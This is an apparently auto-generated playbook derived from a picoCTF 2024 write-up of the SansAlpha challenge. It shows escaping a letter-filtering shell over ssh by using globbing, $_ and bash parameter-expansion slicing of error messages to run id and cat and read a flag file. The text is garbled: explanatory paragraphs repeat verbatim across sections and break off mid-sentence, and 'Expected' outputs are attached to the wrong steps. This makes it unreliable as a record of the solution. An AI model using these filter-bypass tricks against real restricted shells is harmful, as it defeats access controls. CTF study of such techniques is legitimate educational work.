# SansAlpha

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AEE494D48657A2E5`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2024/General_Skills/SansAlpha.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/General_Skills/SansAlpha.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/436

## Concept

Challenge link: https://learn.cylabacademy.org/library/436

## Objective

Reproduce the documented solution for SansAlpha and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Connect to the site
- Trying to understand the shell
- Trying to understand the shell (command 2)

## Tools

python, strings, file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/436

**Expected:** Level: Medium
Points: 400
Tags: General Skills, picoCTF 2024, bash, ssh, browser_webshell_solvable, shell_escape
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: LOIC SHEMA / SYREAL

Description:
The Multiverse is within your grasp! Unfortunately, the server that contains the secrets of 
the multiverse is in a universe where keyboards only have numbers and (most) symbols.

ssh -p 61383 ctf-player@mimas.picoctf.net
Use password: <REDACTED_SECRET>

Hints:
1. Where can you get some letters?

### analysis: Connect to the site

We begin by connecting to the site Hhm, we have a weird non-standard shell.

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$ ssh -p 61383 ctf-player@mimas.picoctf.net
The authenticity of host '[mimas.picoctf.net]:61383 ([{target_ip}]:61383)' can't be established.
ED25519 key fingerprint is SHA256:n/hDgUtuTTF85Id7k2fxmHvb6rrLrACHNM6xLZ46AqQ.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[mimas.picoctf.net]:61383' (ED25519) to the list of known hosts.
ctf-player@mimas.picoctf.net's password:
<REDACTED_SECRET> to Ubuntu 20.04.3 LTS (GNU/Linux 6.5.0-1016-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

SansAlpha$ ls -la
SansAlpha: Unknown character detected
SansAlpha$ id
SansAlpha: Unknown character detected
SansAlpha$
```

### exploitation: Trying to understand the shell

Now we try to understand the shell and do some basic enumeration. Maybe we can quote the commands? Nope. Can we use command substitution? Not that either. We can run exit though but that isn't very helpful. Entering an empty command reveal the name of the running script (/usr/local/sansalpha.py) when erroring out

```bash
SansAlpha$ "ls"
SansAlpha: Unknown character detected
SansAlpha$ 'ls'
SansAlpha: Unknown character detected
SansAlpha$
```

**Expected:** SansAlpha$ $(ls)
SansAlpha: Unknown character detected
SansAlpha$ `ls`
SansAlpha: Unknown character detected
SansAlpha$

### exploitation: Trying to understand the shell (command 2)

Now we try to understand the shell and do some basic enumeration. Maybe we can quote the commands? Nope. Can we use command substitution? Not that either. We can run exit though but that isn't very helpful. Entering an empty command reveal the name of the running script (/usr/local/sansalpha.py) when erroring out

```bash
SansAlpha$ exit
Connection to mimas.picoctf.net closed.

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$
```

**Expected:** SansAlpha$ $(ls)
SansAlpha: Unknown character detected
SansAlpha$ `ls`
SansAlpha: Unknown character detected
SansAlpha$

### exploitation: Trying to understand the shell (command 3)

Now we try to understand the shell and do some basic enumeration. Maybe we can quote the commands? Nope. Can we use command substitution? Not that either. We can run exit though but that isn't very helpful. Entering an empty command reveal the name of the running script (/usr/local/sansalpha.py) when erroring out

```bash
SansAlpha$
Traceback (most recent call last):
  File "/usr/local/sansalpha.py", line 12, in 
    if user_in[-1] != "\n":
IndexError: string index out of range
Connection to mimas.picoctf.net closed.
```

**Expected:** SansAlpha$ $(ls)
SansAlpha: Unknown character detected
SansAlpha$ `ls`
SansAlpha: Unknown character detected
SansAlpha$

### analysis: Listing files

If we type * we will try to execute the first file/directory in the current directory with all the other files and directories as arguments Then we can use $_ which is a special variable/parameter in bash that holds the last argument of the previous command So the last file in the current directory is on-calastran.txt. If we run */* we can see that blargh is a directory containing the flag.txt file There is also an on-alpha-9.txt file in the blargh directory Another variable we can use is $- tha

```bash
SansAlpha$ *
bash: blargh: command not found
```

### analysis: Listing files (command 2)

If we type * we will try to execute the first file/directory in the current directory with all the other files and directories as arguments Then we can use $_ which is a special variable/parameter in bash that holds the last argument of the previous command So the last file in the current directory is on-calastran.txt. If we run */* we can see that blargh is a directory containing the flag.txt file There is also an on-alpha-9.txt file in the blargh directory Another variable we can use is $- tha

```bash
SansAlpha$ $_
bash: on-calastran.txt: command not found
```

### analysis: Listing files (command 3)

If we type * we will try to execute the first file/directory in the current directory with all the other files and directories as arguments Then we can use $_ which is a special variable/parameter in bash that holds the last argument of the previous command So the last file in the current directory is on-calastran.txt. If we run */* we can see that blargh is a directory containing the flag.txt file There is also an on-alpha-9.txt file in the blargh directory Another variable we can use is $- tha

```bash
SansAlpha$ */*
bash: blargh/flag.txt: Permission denied
```

### exfiltration: Extracting characters

Following the challenge hint we can extract characters from variables with parameter expansion on the form ${parameter:offset:length}. Like this It works more or less like slicing of strings in Python. If we combine a lot of tricks, i.e. quoting, command substitution, parameter expansion and redirection of stderr to stdout, we can extract whatever characters we have from our shell variables, including any error messages. For example, we can execute id from the $- variable Or execute cat * by ext

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$ CAJAC=abcdefghijklmnopqrstuvwxyz

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$ echo ${CAJAC:0:3}
abc

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$ echo ${CAJAC:0:5}
abcde

┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2024/General_Skills/SansAlpha]
└─$ echo ${CAJAC:3:10}
defghijklm
```

**Expected:** SansAlpha$ "$($- 2>&1)"; ${_:7:1}${_:20:1}
bash: bash: himBHs: command not found: command not found
uid=1000(ctf-player) gid=1000(ctf-player) groups=1000(ctf-player)

### exfiltration: Extracting characters (command 2)

Following the challenge hint we can extract characters from variables with parameter expansion on the form ${parameter:offset:length}. Like this It works more or less like slicing of strings in Python. If we combine a lot of tricks, i.e. quoting, command substitution, parameter expansion and redirection of stderr to stdout, we can extract whatever characters we have from our shell variables, including any error messages. For example, we can execute id from the $- variable Or execute cat * by ext

```bash
SansAlpha$ *; ${_:3:2}${_:8:1} *
bash: blargh: command not found
cat: blargh: Is a directory
The Calastran multiverse is a complex and interconnected web of realities, each
with its own distinct characteristics and rules. At its core is the Nexus, a
cosmic hub that serves as the anchor point for countless universes and
dimensions. These realities are organized into Layers, with each Layer
representing a unique level of existence, ranging from the fundamental building
blocks of reality to the most intricate and fantastical realms. Travel between
Layers is facilitated by Quantum Bridges, mysterious conduits that allow
individuals to navigate the multiverse. Notably, the Calastran multiverse
exhibits a dynamic nature, with the Fabric of Reality continuously shifting and
evolving. Within this vast tapestry, there exist Nexus Nodes, focal points of
immense energy that hold sway over the destinies of entire universes. The
enigmatic Watchers, ancient beings attuned to the ebb and flow of the
multiverse, observe and influence key events. While the structure of Calastran
embraces diversity, it also poses challenges, as the delicate balance between
the Layers requires vigilance to prevent catastrophic breaches and maintain the
cosmic harmony.
```

**Expected:** SansAlpha$ "$($- 2>&1)"; ${_:7:1}${_:20:1}
bash: bash: himBHs: command not found: command not found
uid=1000(ctf-player) gid=1000(ctf-player) groups=1000(ctf-player)

### flag_recovery: Get the flag

Finally, to get the flag we can issue cat */????.??? For additional information, please see the references below.

```bash
SansAlpha$ *; ${_:3:2}${_:8:1} */????.???
bash: blargh: command not found
return 0 <REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2024/General_Skills/SansAlpha.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2024/General_Skills/SansAlpha.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
